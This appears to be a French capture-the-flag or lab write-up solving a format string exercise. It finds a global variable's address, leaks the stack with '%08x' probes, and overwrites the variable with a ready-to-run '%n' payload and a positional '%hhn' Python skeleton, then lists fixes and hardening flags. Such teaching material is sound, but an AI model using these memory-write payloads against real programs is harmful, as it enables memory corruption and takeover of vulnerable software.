# ex08 — Format String Exploit (stack‑indexed `%n`)

## Objectif
Déclencher la ligne de réussite :
```
you have modified the target :)
```
en exploitant une **chaîne de format** dans `printf(buf)` pour écrire dans la variable globale `target`.

---

## Reconnaissance et configuration

### 1) Trouver `target`
```bash
objdump -t ./bin | grep -i '\btarget\b'
```
Exemple de sortie (l'adresse correspondra à votre binaire) :
```
080496f4 g     O .bss  00000004 target
```
Ainsi, `target` est une variable globale inscriptible de 4 octets à l'adresse **0x080496f4**.

### 2) Confirmez la vulnérabilité
```bash
gdb -q ./bin
(gdb) break vuln
(gdb) run
(gdb) disassemble vuln
```
Vous verrez l'entrée via `fgets` vers un tampon de pile et **`printf(buf)`** (sans chaîne de format) → bug classique de chaîne de format.

---

## Fuite de la disposition de la pile (trouvez combien de `%x` jusqu'à ce que nous atteignions notre tampon)

Testez avec un vidage hexadécimal (chemin stdin) :
```bash
python -c "print('AAAA ' + ' %08x' * 20)" | ./bin
```
Recherchez `41414141` dans la sortie — cela prouve que les octets de votre tampon apparaissent comme des **arguments variadiques** pour `printf`.  
Comptez combien de `%08x` il a fallu pour y parvenir ; dans notre exécution, l'utilisation de **10** a bien fonctionné avec la charge utile finale.

---

## Exploit final (votre charge utile fonctionnelle)

Nous plaçons l'**adresse de `target`** (little-endian) au début du tampon afin que, en raison de la disposition de la pile, `printf` la traite finalement comme le prochain argument variadic lorsqu'il traite `%n`. Nous complétons ensuite avec une largeur importante afin que les « caractères imprimés jusqu'à présent » correspondent à la valeur requise par la vérification du programme, et enfin, nous utilisons `%n` pour écrire cette valeur dans `target`.

```bash
python -c "print '\xf4\x96\x04\x08' + '%x'*10 + '%16930052x' + '%n'" | ./bin
```
Explication :

- `\xf4\x96\x04\x08` → `0x080496f4` (adresse de `target`) en **little endian**.
- `“%x”*10` → consomme 10 « arguments » de pile afin que le suivant corresponde à votre adresse en ligne.
- `“%16930052x”` → imprime un remplissage pour amener le **nombre d'octets** à la valeur attendue par le programme.
- `“%n”` → écrit ce nombre d'octets à l'adresse actuellement « pointée » par l'argument variadique suivant → votre `target`.
- Sortie :
```
  you have modified the target :)
```

> Remarque : sans **paramètres positionnels** (par exemple, `%4$n`), les sondes `%x` sont utilisées pour **parcourir** la pile afin que l'adresse en ligne se trouve dans le bon emplacement lorsque `%n` s'exécute. C'est pourquoi vous avez d'abord mappé la disposition avec la fuite `%08x`, puis utilisé `“%x”*10` dans la charge utile finale.

---

## Alternative plus sûre / déterministe (écritures positionnelles et par octet)

Pour plus de contrôle, vous pouvez utiliser des spécificateurs **positionnels** et `%hhn` pour écrire un octet à la fois (et éviter un remplissage trop important) :

```python
# Exemple de squelette (version argv)
import os, struct
ADDR = 0x080496f4
POS  = 4  # discovered with a %p/%x probe
payload  = struct.pack("<I", ADDR) + b"%1c%" + str(POS).encode() + b"$hhn"
os.execv(b"./bin", [b"./bin", payload])
```

Pour écrire une valeur spécifique de 4 octets (par exemple, 0xDEADBEEF), ajoutez quatre adresses (`ADDR, ADDR+1, ADDR+2, ADDR+3`) et émettez quatre `%hhn` avec remplissage ; consultez le fichier README de l'exemple 07 pour obtenir un extrait complet.

---

## Pourquoi cela fonctionne-t-il ?
- `printf` traite votre entrée comme une **chaîne de format** et lit les arguments supplémentaires à partir de la **pile**.
- Comme votre tampon se trouve dans la pile, les octets **après** la chaîne de format peuvent également être interprétés comme des « arguments », y compris les pointeurs que vous insérez (comme l'adresse de `target`).
- `%n` écrit le **nombre actuel de caractères imprimés** à l'adresse fournie via ces « arguments ».

---

## Renforcement / Correction
- N'appelez jamais `printf(buf)` avec `buf` contrôlé par l'attaquant ; procédez toujours comme suit :
```c
  printf("%s", buf);
```
- Envisagez d'utiliser `fputs(buf, stdout);` pour les chaînes brutes.
- Compilez avec :
```bash
gcc -Wformat -Wformat-security -D_FORTIFY_SOURCE=2 -O2       -fstack-protector-strong -fPIE -pie -Wl,-z,relro,-z,now -o bin fixed.c   
```

---

## Récapitulatif des commandes

```bash
objdump -t ./bin | grep -i '\btarget\b'

gdb -q ./bin <<'GDB'
set disassembly-flavor intel
break vuln
run
disassemble vuln
quit
GDB

python -c "print('AAAA ' + ' %08x' * 20)" | ./bin
python -c "print '\xf4\x96\x04\x08' + '%x'*10 + '%16930052x' + '%n'" | ./bin
```

**Statut :** ✅ Message de réussite obtenu grâce à l'écriture de la chaîne de format `%n` dans `target`.
